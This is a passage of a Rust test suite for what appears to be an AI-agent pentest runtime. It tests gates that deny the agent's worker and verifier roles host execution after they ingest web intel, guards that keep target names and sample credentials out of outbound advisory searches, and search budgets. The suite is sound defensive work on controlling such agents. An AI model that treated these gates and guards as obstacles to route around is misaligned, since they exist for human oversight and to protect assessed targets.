            _ => continue,
        }
    };
    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .resolve_approval(
            rev,
            &pending.id,
            ApprovalDecision::ApprovedOnce,
            Some("#90 test".into()),
        )
        .unwrap();
    assert_eq!(paused.await.unwrap().unwrap().status, 200);

    let err = broker
        .exec_shell(ActorRole::Worker, "worker-1", gate_echo())
        .await
        .unwrap_err();
    assert!(
        matches!(&err, RuntimeError::Denied(reason) if reason.contains("allow_local_exec_after_intel")),
        "{err:?}"
    );
    // The same holds for a script the model wrote itself after ingesting intel: the gate
    // keys on the ledger state, not on artifact references.
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "tools/harmless.sh",
            b"#!/bin/sh\necho written-after-intel\n",
        )
        .unwrap();
    let written_script = ShellExecRequest {
        args: vec!["tools/harmless.sh".into()],
        ..gate_echo()
    };
    let err = broker
        .exec_shell(ActorRole::Worker, "worker-1", written_script.clone())
        .await
        .unwrap_err();
    assert!(
        matches!(&err, RuntimeError::Denied(reason) if reason.contains("allow_local_exec_after_intel")),
        "{err:?}"
    );
    let err = broker
        .crystallize_tool(
            ActorRole::Worker,
            "worker-1",
            "tool-90",
            "poc-90",
            "runs the downloaded PoC",
            None,
            "tools/poc-90.sh",
            b"#!/bin/sh\necho poc\n",
            "poc-90",
        )
        .unwrap_err();
    assert!(
        matches!(&err, RuntimeError::Denied(reason) if reason.contains("allow_local_exec_after_intel"))
    );
    let state = broker.store().read_arc().unwrap();
    for tool in ["shell_exec", "crystallize_tool"] {
        assert!(
            state.executions.values().any(|r| r.tool == tool
                && r.status == ExecutionStatus::Denied
                && r.actor == ActorRole::Worker
                && r.error
                    .as_deref()
                    .is_some_and(|e| e.contains("allow_local_exec_after_intel"))),
            "no Denied ledger entry for {tool}"
        );
    }
    assert!(!state.crystallized_tools.contains_key("tool-90"));
    assert_eq!(
        state.evaluate_risk(RiskActionClass::CredentialUse, None),
        RiskTier::Approve
    );
    assert_eq!(
        state.evaluate_risk(RiskActionClass::NetworkRead, None),
        RiskTier::Auto
    );
    drop(state);
    // `VerificationSpec::CommandPoC` reaches the host through the same gate: the Verifier
    // gets a not-executed receipt, and nothing is run (so nothing is judged) on that basis.
    let measured = broker
        .store()
        .read_arc()
        .unwrap()
        .target_measured_artifacts
        .iter()
        .next()
        .expect("an in-scope request was measured earlier")
        .clone();
    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-90-command-poc".into(),
                title: "Command PoC after intel ingestion".into(),
                class: FindingClass::BrokenAccessControl,
                severity_candidate: SeverityCandidate::High,
                cwe: None,
                target: target_origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [measured].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "sh".into(),
                    args: vec!["-c".into(), "echo GATE-90-RAN".into()],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("GATE-90-RAN".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 5,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    let receipt = broker
        .run_verification("verifier-90", None, "f-90-command-poc")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Inconclusive);
    assert!(
        receipt.summary.contains("PoC was not executed")
            && receipt.summary.contains("allow_local_exec_after_intel"),
        "{}",
        receipt.summary
    );
    let report: serde_json::Value = serde_json::from_slice(
        &broker
            .store()
            .read_artifact(receipt.artifact_hashes.first().unwrap())
            .unwrap(),
    )
    .unwrap();
    assert_eq!(
        report.pointer("/kind"),
        Some(&serde_json::json!("command_poc"))
    );
    assert_eq!(
        report.pointer("/status"),
        Some(&serde_json::json!("inconclusive_not_executed"))
    );
    assert!(
        report
            .pointer("/reason")
            .and_then(serde_json::Value::as_str)
            .is_some_and(|r| r.contains("allow_local_exec_after_intel")),
        "{report}"
    );
    assert!(
        broker
            .store()
            .read_arc()
            .unwrap()
            .executions
            .values()
            .any(|r| r.tool == "shell_exec"
                && r.actor == ActorRole::Verifier
                && r.status == ExecutionStatus::Denied),
        "no Denied ledger entry for the Verifier's CommandPoC"
    );
    // The Operator is never locked out of the machine.
    broker
        .exec_shell(ActorRole::Operator, "operator", gate_echo())
        .await
        .unwrap();

    // Explicit risk acceptance: the gate opens, writes stay on Auto.
    set_policy(
        &broker,
        |policy| {
            policy.web_intel.allow_local_exec_after_intel = true;
            policy.web_intel.allow_auto_write_after_intel = true;
        },
        "#90 test: accept the risk",
    );
    broker
        .exec_shell(ActorRole::Worker, "worker-1", gate_echo())
        .await
        .unwrap();
    let run = broker
        .exec_shell(ActorRole::Worker, "worker-1", written_script)
        .await
        .unwrap();
    assert!(
        run.stdout_preview.contains("written-after-intel"),
        "the script itself is harmless: {}",
        run.stdout_preview
    );
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            mutating_post(&target_origin, "accepted=1"),
        )
        .await
        .unwrap();
    while let Ok(event) = rx.try_recv() {
        assert!(!matches!(event, RuntimeEvent::ApprovalPending { .. }));
    }

    // An offline Docker sandbox is not a host-side execution path.
    set_policy(
        &broker,
        |policy| {
            policy.web_intel.allow_local_exec_after_intel = false;
            policy.sandbox = SandboxMode::Docker {
                image: "alpine:3.20".into(),
                network_enabled: false,
            };
        },
        "#90 test: offline docker",
    );
    let state = broker.store().read_arc().unwrap();
    assert_eq!(
        broker.web_intel_exec_gate_reason(&state, ActorRole::Worker),
        None
    );
    drop(state);
    set_policy(
        &broker,
        |policy| {
            policy.sandbox = SandboxMode::Docker {
                image: "alpine:3.20".into(),
                network_enabled: true,
            };
        },
        "#90 test: docker with networking",
    );
    let state = broker.store().read_arc().unwrap();
    assert!(
        broker
            .web_intel_exec_gate_reason(&state, ActorRole::Worker)
            .is_some()
    );
    assert!(
        broker
            .web_intel_exec_gate_reason(&state, ActorRole::Verifier)
            .is_some()
    );
    assert_eq!(
        broker.web_intel_exec_gate_reason(&state, ActorRole::Operator),
        None
    );

    target_task.abort();
}

const NO_PROXY_CHILD_MARK: &str = "HOLMES_90_NO_PROXY_CHILD";
const NO_PROXY_CHILD_TEST: &str = "tests::issue_90_intel_transport_ignores_environment_proxies";

/// Matrix item 2: with `HTTP_PROXY` / `HTTPS_PROXY` / `ALL_PROXY` all pointing at a loopback
/// proxy, `web_fetch` still connects to the address it pinned itself, by that hostname.
/// Environment proxies are read when a client is built, so the probe runs as a child test
/// process of this binary with those variables set.
#[tokio::test]
async fn issue_90_intel_transport_ignores_environment_proxies() {
    if std::env::var_os(NO_PROXY_CHILD_MARK).is_none() {
        let (proxy_port, proxy_hits) = spawn_counting_proxy().await;
        let proxy = format!("http://127.0.0.1:{proxy_port}");
        let output = tokio::time::timeout(
            Duration::from_secs(180),
            tokio::process::Command::new(std::env::current_exe().unwrap())
                .args([
                    "--exact",
                    NO_PROXY_CHILD_TEST,
                    "--nocapture",
                    "--test-threads=1",
                ])
                .env(NO_PROXY_CHILD_MARK, "1")
                .env("HOLMES_90_PROXY_PORT", proxy_port.to_string())
                .env("HTTP_PROXY", &proxy)
                .env("http_proxy", &proxy)
                .env("HTTPS_PROXY", &proxy)
                .env("https_proxy", &proxy)
                .env("ALL_PROXY", &proxy)
                .env("all_proxy", &proxy)
                .env_remove("NO_PROXY")
                .env_remove("no_proxy")
                .stdin(std::process::Stdio::null())
                .output(),
        )
        .await
        .expect("child test process timed out")
        .expect("spawn child test process");
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        assert!(output.status.success(), "child probe failed:\n{text}");
        assert!(
            text.contains("HOLMES_90_CHILD_PROBE_OK"),
            "child probe did not report:\n{text}"
        );
        // Exactly the control request, nothing from `web_fetch`.
        assert_eq!(
            *proxy_hits.lock().unwrap(),
            vec!["GET http://control.example.test:1/control HTTP/1.1".to_string()]
        );
        return;
    }

    let proxy_port: u16 = std::env::var("HOLMES_90_PROXY_PORT")
        .unwrap()
        .parse()
        .unwrap();
    let temp = tempfile::tempdir().unwrap();
    let (port, log) = spawn_intel_standin(vec![StandinRoute {
        path: "/pinned",
        status: 200,
        content_type: "text/plain",
        body: "pinned-stand-in-ok",
        location: None,
    }])
    .await;
    let mut policy = intel_policy();
    policy.upstream_proxy = Some(format!("http://127.0.0.1:{proxy_port}"));
    policy.web_intel.fetch_allowed_hosts = vec!["docs.example.test".into()];
    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::Cidr {
            cidr: "192.0.2.0/24".into(),
            notes: None,
        }],
        policy,
    );
    // Resolves to a public address (accepted), served by the loopback stand-in on `port`.
    broker.set_web_intel_test_dns("docs.example.test", vec!["93.184.216.34".parse().unwrap()]);
    // Positive control: a client built without `.no_proxy()` does go through the environment
    // proxy, which answers 502. The environment is therefore in force for this process.
    let control = reqwest::Client::builder()
        .build()
        .unwrap()
        .get("http://control.example.test:1/control")
        .send()
        .await
        .unwrap();
    assert_eq!(control.status().as_u16(), 502);

    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch(&format!("http://docs.example.test:{port}/pinned"), None),
        )
        .await
        .unwrap();
    assert_eq!(res.markdown, "pinned-stand-in-ok");
    let requests = log.requests.lock().unwrap().clone();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].0, "GET /pinned HTTP/1.1");
    assert_eq!(requests[0].1, format!("docs.example.test:{port}"));
    eprintln!("HOLMES_90_CHILD_PROBE_OK");
}

/// Matrix items 5 and 7 on the key-free channel: routes, merged advisories, ledger record,
/// guard over every argument, and `evidence_artifact_hash` as local bookkeeping only.
#[tokio::test]
async fn issue_90_free_key_channel_queries_osv_github_and_nvd() {
    let temp = tempfile::tempdir().unwrap();
    let (port, log) = spawn_intel_standin(vec![
        StandinRoute {
            path: "/v1/query",
            status: 200,
            content_type: "application/json",
            body: r#"{"vulns":[{"id":"PYSEC-2025-0001","aliases":["CVE-2025-1111","GHSA-aaaa-bbbb-cccc"],"summary":"Path traversal in demo-pkg","affected":[{"ranges":[{"events":[{"introduced":"0"},{"fixed":"1.2.3"}]}]}],"references":[{"url":"https://osv.dev/vulnerability/PYSEC-2025-0001"}]}]}"#,
            location: None,
        },
        StandinRoute {
            path: "/advisories",
            status: 200,
            content_type: "application/json",
            body: r#"[{"ghsa_id":"GHSA-aaaa-bbbb-cccc","identifiers":["GHSA-aaaa-bbbb-cccc","CVE-2025-1111"],"summary":"Path traversal in demo-pkg","severity":"moderate","vulnerabilities":[{"first_patched_version":{"identifier":"1.2.3"}}],"references":[{"url":"https://github.com/advisories/GHSA-aaaa-bbbb-cccc"}],"published_at":"2025-01-01T00:00:00Z"}]"#,
            location: None,
        },
        StandinRoute {
            path: "/rest/json/cves/2.0",
            status: 200,
            content_type: "application/json",
            body: r#"{"vulnerabilities":[{"cve":{"id":"CVE-2025-1111","descriptions":[{"lang":"en","value":"Demo description"}],"metrics":{"cvssMetricV31":[{"cvssData":{"baseSeverity":"HIGH"}}]},"references":[{"url":"https://nvd.nist.gov/vuln/detail/CVE-2025-1111"}],"configurations":[{"nodes":[{"cpeMatch":[{"criteria":"cpe:2.3:a:demo:demo-pkg:*:*:*:*:*:*:*:*"}]}]}],"cisaExploitAdd":"2025-02-01"}}]}"#,
            location: None,
        },
    ])
    .await;
    let standin = format!("http://127.0.0.1:{port}");
    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::WebOrigin {
            origin: "https://app.acme-bank.test".into(),
            notes: None,
        }],
        intel_policy(),
    );
    for host in ["api.osv.dev", "api.github.com", "services.nvd.nist.gov"] {
        broker.set_web_intel_test_endpoint(host, &standin);
    }
    let keyword = || StructuredIntelQuery {
        query: "spring framework auth bypass".into(),
        ..Default::default()
    };
    let package = || StructuredIntelQuery {
        query: "demo-pkg 1.2.2 path traversal".into(),
        ecosystem: Some("pip".into()),
        package: Some("demo-pkg".into()),
        version: Some("1.2.2".into()),
        cve_id: None,
    };
    let cve = || StructuredIntelQuery {
        query: "what is CVE-2025-1111".into(),
        ..Default::default()
    };

    // Routing: a CVE id anywhere in the query, a complete package coordinate, else keywords.
    assert_eq!(keyword().route(), IntelRoute::Keyword);
    assert_eq!(package().route(), IntelRoute::Package);
    assert_eq!(cve().route(), IntelRoute::Cve);
    assert_eq!(
        StructuredIntelQuery {
            query: "demo-pkg".into(),
            ecosystem: Some("pip".into()),
            package: Some("demo-pkg".into()),
            version: None,
            cve_id: None,
        }
        .route(),
        IntelRoute::Keyword
    );

    // Guard first: the target name never leaves the host, nothing is sent.
    let err = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "acme-bank.test login bypass".into(),
                ..Default::default()
            },
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("target domain")),
        "{err:?}"
    );
    let err = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "path traversal".into(),
                package: Some("app.acme-bank.test".into()),
                ..Default::default()
            },
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("`package`")),
        "{err:?}"
    );
    assert_eq!(log.len(), 0);

    // Package coordinate: OSV by POST, GitHub Advisories by `affects` + `ecosystem`.
    let out = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &package(),
            Some("intent-1"),
            None,
        )
        .await
        .unwrap();
    assert_eq!(out["mode"], "structured_free_key");
    assert_eq!(out["route"], "Package");
    let requests = log.requests.lock().unwrap().clone();
    assert_eq!(requests.len(), 2);
    assert_eq!(requests[0].0, "POST /v1/query HTTP/1.1");
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&requests[0].2).unwrap(),
        serde_json::json!({"package": {"name": "demo-pkg", "ecosystem": "PyPI"}, "version": "1.2.2"})
    );
    assert_eq!(
        requests[1].0,
        "GET /advisories?affects=demo-pkg%401.2.2&ecosystem=pip HTTP/1.1"
    );
    let github_head = log.heads.lock().unwrap()[1].to_ascii_lowercase();
    assert!(
        github_head.contains("x-github-api-version: 2022-11-28"),
        "{github_head}"
    );
    assert!(
        github_head.contains("accept: application/vnd.github+json"),
        "{github_head}"
    );
    let advisories = out["advisories"].as_array().unwrap();
    assert_eq!(advisories.len(), 1);
    assert_eq!(advisories[0]["key"], "CVE-2025-1111");
    assert_eq!(
        advisories[0]["sources"],
        serde_json::json!(["osv", "github"])
    );
    assert_eq!(
        advisories[0]["fixed_versions"],
        serde_json::json!(["1.2.3"])
    );
    assert_eq!(advisories[0]["severity"], "moderate");
    let state = broker.store().read_arc().unwrap();
    assert_eq!(state.web_searches_used, 1);
    assert_eq!(state.web_fetches_used, 0);
    let record = state
        .executions
        .values()
        .find(|r| r.tool == WEB_SEARCH_TOOL && r.status == ExecutionStatus::Succeeded)
        .unwrap();
    assert_eq!(record.intent_id.as_deref(), Some("intent-1"));
    assert_eq!(record.intel_usage.as_ref().unwrap().search_calls, 2);
    let hash = out["artifact_hash"].as_str().unwrap();
    assert!(record.artifact_hashes.contains(hash));
    assert_eq!(
        state.artifacts[hash].media_type,
        WEB_INTEL_SEARCH_MEDIA_TYPE
    );
    drop(state);

    // CVE id taken from the query: NVD `cveIds` and GitHub `cve_id`; records merge by CVE.
    log.clear();
    let out = broker
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &cve(), None, None)
        .await
        .unwrap();
    assert_eq!(out["route"], "Cve");
    assert_eq!(
        log.request_lines(),
        vec![
            "GET /rest/json/cves/2.0?cveIds=CVE-2025-1111 HTTP/1.1".to_string(),
            "GET /advisories?cve_id=CVE-2025-1111 HTTP/1.1".to_string(),
        ]
    );
    let advisories = out["advisories"].as_array().unwrap();
    assert_eq!(advisories.len(), 1);
    assert_eq!(advisories[0]["key"], "CVE-2025-1111");
    assert_eq!(
        advisories[0]["sources"],
        serde_json::json!(["nvd", "github"])
    );
    assert_eq!(
        advisories[0]["ids"],
        serde_json::json!(["CVE-2025-1111", "GHSA-aaaa-bbbb-cccc"])
    );
    assert_eq!(advisories[0]["severity"], "HIGH");
    assert_eq!(advisories[0]["known_exploited"], true);
    assert_eq!(
        advisories[0]["fixed_versions"],
        serde_json::json!(["1.2.3"])
    );
    assert_eq!(advisories[0]["references"].as_array().unwrap().len(), 2);
    assert_eq!(
        advisories[0]["cpes"],
        serde_json::json!(["cpe:2.3:a:demo:demo-pkg:*:*:*:*:*:*:*:*"])
    );

    // `evidence_artifact_hash` is bookkeeping: linked on the ledger, absent from the wire.
    log.clear();
    let evidence = broker
        .store()
        .store_artifact(
            ActorRole::Runtime,
            "http_request",
            "application/json",
            "GET https://app.acme-bank.test/api/config",
            br#"{"version":"2.4.1","internal_note":"acme-bank.test prod"}"#,
        )
        .unwrap();
    let out = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &cve(),
            Some("intent-2"),
            Some(&evidence.hash),
        )
        .await
        .unwrap();
    assert_eq!(
        log.request_lines(),
        vec![
            "GET /rest/json/cves/2.0?cveIds=CVE-2025-1111 HTTP/1.1".to_string(),
            "GET /advisories?cve_id=CVE-2025-1111 HTTP/1.1".to_string(),
        ]
    );
    let state = broker.store().read_arc().unwrap();
    let record = state
        .executions
        .values()
        .find(|r| r.intent_id.as_deref() == Some("intent-2"))
        .unwrap();
    assert_eq!(record.artifact_hashes.len(), 2);
    assert!(record.artifact_hashes.contains(&evidence.hash));
    let sent = broker
        .store()
        .read_artifact(out["artifact_hash"].as_str().unwrap())
        .unwrap();
    assert!(!String::from_utf8_lossy(&sent).contains("internal_note"));
    let err = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &cve(),
            None,
            Some(&"0".repeat(64)),
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("does not belong to this Case")),
        "{err:?}"
    );
    drop(state);

    // A failing source is reported, and does not fail the call.
    log.clear();
    broker.set_web_intel_test_endpoint("services.nvd.nist.gov", "http://127.0.0.1:9");
    let out = broker
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &keyword(), None, None)
        .await
        .unwrap();
    assert_eq!(out["route"], "Keyword");
    assert_eq!(out["advisories"], serde_json::json!([]));
    let sources = out["sources"].as_array().unwrap();
    assert_eq!(sources.len(), 1);
    assert_eq!(sources[0]["source"], "nvd");
    assert_eq!(sources[0]["status"], "error");

    // The search budget is ledger-folded as well (a call with a failing source still counts:
    // its sources were queried).
    let state = broker.store().read_arc().unwrap();
    assert_eq!(state.web_searches_used, 4);
    let revision = state.revision;
    let mut policy = state.policy.clone();
    policy.web_intel.max_searches_per_case = 4;
    broker
        .store()
        .update_policy(revision, policy, "#90 test: exhaust the search budget")
        .unwrap();
    drop(state);
    let err = broker
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &keyword(), None, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("web_search budget")),
        "{err:?}"
    );

    // Opt-in: closed by default.
    let closed = setup_broker(
        &temp.path().join("closed"),
        vec![TargetSpec::Cidr {
            cidr: "192.0.2.0/24".into(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );
    let err = closed
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &keyword(), None, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("disabled by Case policy")),
        "{err:?}"
    );
    let err = closed
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/a", None),
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("disabled by Case policy")),
        "{err:?}"
    );
}

#[tokio::test]
async fn issue_90_review_fixes_padded_credentials_github_rest_schema_and_concurrent_budget() {
    let temp = tempfile::tempdir().unwrap();

    // 1. Padded `Basic` / `Bearer` secrets containing `=` and double-percent-encoded names/secrets
    //    must be caught by `IntelGuard`.
    let broker = setup_broker(
        &temp.path().join("cred-guard"),
        vec![
            TargetSpec::WebOrigin {
                origin: "https://app.acme-bank.test".into(),
                notes: None,
            },
            TargetSpec::Organization {
                id: "org-nw".into(),
                name: "Northwind Traders".into(),
                aliases: Vec::new(),
                icp_or_asn: None,
                notes: None,
            },
        ],
        intel_policy(),
    );
    std::fs::write(
        broker.store().workspace_dir().join("auth_profiles.json"),
        serde_json::to_vec(&serde_json::json!([
            {
                "id": "basic-1",
                "header_name": "Authorization",
                "header_value": "Basic dXNlcjpzZWNyZXQ="
            },
            {
                "id": "bearer-1",
                "header_name": "Authorization",
                "header_value": "Bearer eyJhbGciOiJIUzI1NiJ9.cGF5bG9hZA=="
            }
        ]))
        .unwrap(),
    )
    .unwrap();
    let state = broker.store().read_arc().unwrap();
    let guard = broker.intel_guard(&state);
    for (label, leaked) in [
        ("full basic b64", "cve lookup dXNlcjpzZWNyZXQ="),
        ("unpadded basic b64", "cve lookup dXNlcjpzZWNyZXQ"),
        ("full bearer b64", "token eyJhbGciOiJIUzI1NiJ9.cGF5bG9hZA=="),
        ("double-encoded basic", "dXNlcjpzZWNyZXQ%253D"),
        ("double-encoded org", "Northwind%2520Traders advisory"),
    ] {
        assert!(
            guard.violation("query", leaked).is_some(),
            "expected IntelGuard violation for {label}: {leaked}"
        );
    }

    // 2. Real GitHub Global Advisories REST schema (`cve_id`, object `identifiers`, string
    //    `first_patched_version`, `html_url`) merges cleanly under `CVE-*` with fixed versions.
    let (port, _log) = spawn_intel_standin(vec![
        StandinRoute {
            path: "/v1/query",
            status: 200,
            content_type: "application/json",
            body: r#"{"vulns":[{"id":"GHSA-9999-8888-7777","aliases":["CVE-2025-9999"],"summary":"OSV summary","affected":[]}]}"#,
            location: None,
        },
        StandinRoute {
            path: "/advisories",
            status: 200,
            content_type: "application/json",
            body: r#"[{"ghsa_id":"GHSA-9999-8888-7777","cve_id":"CVE-2025-9999","html_url":"https://github.com/advisories/GHSA-9999-8888-7777","identifiers":[{"type":"GHSA","value":"GHSA-9999-8888-7777"},{"type":"CVE","value":"CVE-2025-9999"}],"summary":"GitHub summary","severity":"high","vulnerabilities":[{"package":{"ecosystem":"npm","name":"demo-pkg"},"first_patched_version":"2.0.1"}],"references":["https://example.org/advisory"],"published_at":"2025-03-01T00:00:00Z"}]"#,
            location: None,
        },
    ])
    .await;
    let standin = format!("http://127.0.0.1:{port}");
    for host in ["api.osv.dev", "api.github.com"] {
        broker.set_web_intel_test_endpoint(host, &standin);
    }
    let merged = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "demo-pkg".into(),
                ecosystem: Some("npm".into()),
                package: Some("demo-pkg".into()),
                version: Some("2.0.0".into()),
                cve_id: None,
            },
            None,
            None,
        )
        .await
        .unwrap();
    let advisories = merged["advisories"].as_array().unwrap();
    assert_eq!(
        advisories.len(),
        1,
        "OSV and GitHub REST must merge on CVE-2025-9999: {merged}"
    );
    assert_eq!(advisories[0]["key"], "CVE-2025-9999");
    assert_eq!(
        advisories[0]["fixed_versions"],
        serde_json::json!(["2.0.1"])
    );
    assert!(
        advisories[0]["references"]
            .as_array()
            .unwrap()
            .iter()
            .any(|u| u.as_str() == Some("https://github.com/advisories/GHSA-9999-8888-7777")),
        "{merged}"
    );

    // 3. Concurrent Swarm TOCTOU budget gate: 4 parallel tasks against `max_searches_per_case = 1`
    //    and `max_fetches_per_case = 1` while network I/O is slow must admit strictly 1 each.
    let slow_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let slow_addr = slow_listener.local_addr().unwrap();
    let slow_hits = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let slow_hits_srv = std::sync::Arc::clone(&slow_hits);
    let slow_srv = tokio::spawn(async move {
        while let Ok((mut stream, _)) = slow_listener.accept().await {
            let hits = std::sync::Arc::clone(&slow_hits_srv);
            tokio::spawn(async move {
                use tokio::io::{AsyncReadExt, AsyncWriteExt};
                let mut buf = [0u8; 2048];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req_str = String::from_utf8_lossy(&buf[..n]);
                hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                tokio::time::sleep(Duration::from_millis(120)).await;
                let (ct, body) = if req_str.contains("/rest/json/cves/2.0") {
                    ("application/json", r#"{"vulnerabilities":[]}"#)
                } else {
                    ("text/markdown", "# Advisory\n\nSafe text.")
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: {ct}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let mut tight_policy = intel_policy();
    tight_policy.web_intel.max_searches_per_case = 1;
    tight_policy.web_intel.max_fetches_per_case = 1;
    let race_broker = setup_broker(
        &temp.path().join("budget-race"),
        vec![TargetSpec::WebOrigin {
            origin: "https://app.acme-bank.test".into(),
            notes: None,
        }],
        tight_policy,
    );
    let slow_base = format!("http://{slow_addr}");
    for host in ["services.nvd.nist.gov", "github.com"] {
        race_broker.set_web_intel_test_endpoint(host, &slow_base);
    }

    let search_tasks: Vec<_> = (0..4)
        .map(|idx| {
            let b = race_broker.clone();
            tokio::spawn(async move {
                b.web_intel_free_key_search(
                    ActorRole::Worker,
                    &format!("worker-{idx}"),
                    &StructuredIntelQuery {
                        query: format!("spring RCE {idx}"),
                        ..Default::default()
                    },
                    None,
                    None,
                )
                .await
            })
        })
        .collect();
    let mut search_ok = 0usize;
    let mut search_denied = 0usize;
    for t in search_tasks {
        match t.await.unwrap() {
            Ok(_) => search_ok += 1,
            Err(RuntimeError::Denied(r)) if r.contains("web_search budget of 1 is exhausted") => {
                search_denied += 1;
            }
            other => panic!("unexpected search result: {other:?}"),
        }
    }
    assert_eq!((search_ok, search_denied), (1, 3));

    let fetch_tasks: Vec<_> = (0..4)
        .map(|idx| {
            let b = race_broker.clone();
            tokio::spawn(async move {
                b.web_fetch(
                    ActorRole::Worker,
                    &format!("worker-{idx}"),
                    intel_fetch(&format!("https://github.com/advisories/page-{idx}"), None),
                )
                .await
            })
        })
        .collect();
    let mut fetch_ok = 0usize;
    let mut fetch_denied = 0usize;
    for t in fetch_tasks {
        match t.await.unwrap() {
            Ok(_) => fetch_ok += 1,
            Err(RuntimeError::Denied(r)) if r.contains("web_fetch budget of 1 is exhausted") => {
                fetch_denied += 1;
            }
            other => panic!("unexpected fetch result: {other:?}"),
        }
    }
    assert_eq!((fetch_ok, fetch_denied), (1, 3));
    assert_eq!(
        slow_hits.load(std::sync::atomic::Ordering::SeqCst),
        2,
        "strictly 1 upstream search + 1 upstream fetch must hit the network"
    );
    slow_srv.abort();
}

#[test]
fn issue_91_telemetry_rejects_failed_jira_login_and_flask_itsdangerous_csrf_cookies() {
    use crate::telemetry::harvest_http_telemetry;

    let dir = tempfile::tempdir().unwrap();
    let store = CaseStore::new(dir.path().join("case-91-telem"));
    store
        .open_case(
            "case-91-telem",
            "Telemetry false-positive auth primitive regression (#91 Item 1 & Item 3)",
            vec![
                TargetSpec::WebOrigin {
                    origin: "https://jira.corp.test".into(),
                    notes: None,
                },
                TargetSpec::WebOrigin {
                    origin: "https://58.34.165.76".into(),
                    notes: None,
                },
            ],
            BoundaryPolicy::authorized_assessment_default(),
        )
        .unwrap();
    let art = store
        .store_artifact(ActorRole::Runtime, "telemetry", "text/plain", "resp", b"ok")
        .unwrap();

    // 1a. Jira failed password enumeration (`POST /rest/auth/1/session` or `POST /login.jsp`)
    //     returning `200 OK` + `x-ausername: anonymous` + `Set-Cookie: JSESSIONID=...` MUST NOT mint!
    let mut jira_hdrs = BTreeMap::new();
    jira_hdrs.insert("X-AUSERNAME".into(), "anonymous".into());
    jira_hdrs.insert("X-Seraph-LoginReason".into(), "AUTHENTICATED_FAILED".into());
    harvest_http_telemetry(
        &store,
        ActorRole::Worker,
        "worker-1",
        "POST",
        "https://jira.corp.test/rest/auth/1/session",
        200,
        &jira_hdrs,
        &["JSESSIONID=00112233445566778899AABB; Path=/; HttpOnly".into()],
        r#"{"errorMessages":["Login failed"]}"#,
        Some(&art.hash),
    );
    // 1b. Re-rendered HTML login page (`200 OK` containing `<input type="password">`) MUST NOT mint!
    harvest_http_telemetry(
        &store,
        ActorRole::Worker,
        "worker-1",
        "POST",
        "https://jira.corp.test/login.jsp",
        200,
        &BTreeMap::new(),
        &["JSESSIONID=FFEEDDCCBBAA9988; Path=/; HttpOnly".into()],
        r#"<html><body><form><input name="os_username"><input type="password" name="os_password"></form></body></html>"#,
        Some(&art.hash),
    );
    assert!(
        store.read_arc().unwrap().primitives.is_empty(),
        "failed Jira logins with anonymous JSESSIONID or password form must never mint auto-prim-auth-*"
    );

    // 2. Apache Superset / Flask-AppBuilder `GET /login/` issuing `itsdangerous` signed CSRF cookie
    //    (`eyJjc3JmX3Rva2VuIjoi...` . 6-byte timestamp . HMAC) MUST NOT trigger `has_jwt_cookie`!
    let flask_csrf_cookie = "session=eyJjc3JmX3Rva2VuIjoiNTRhYmNkZWYxMjM0NTY3ODkwYWJjZGVmIn0.Z0xY2Q.9vK8rP2mX1nQ4tW7yZ0aBcDeFgH; HttpOnly; Path=/";
    harvest_http_telemetry(
        &store,
        ActorRole::Worker,
        "worker-1",
        "GET",
        "https://58.34.165.76/login/",
        200,
        &BTreeMap::new(),
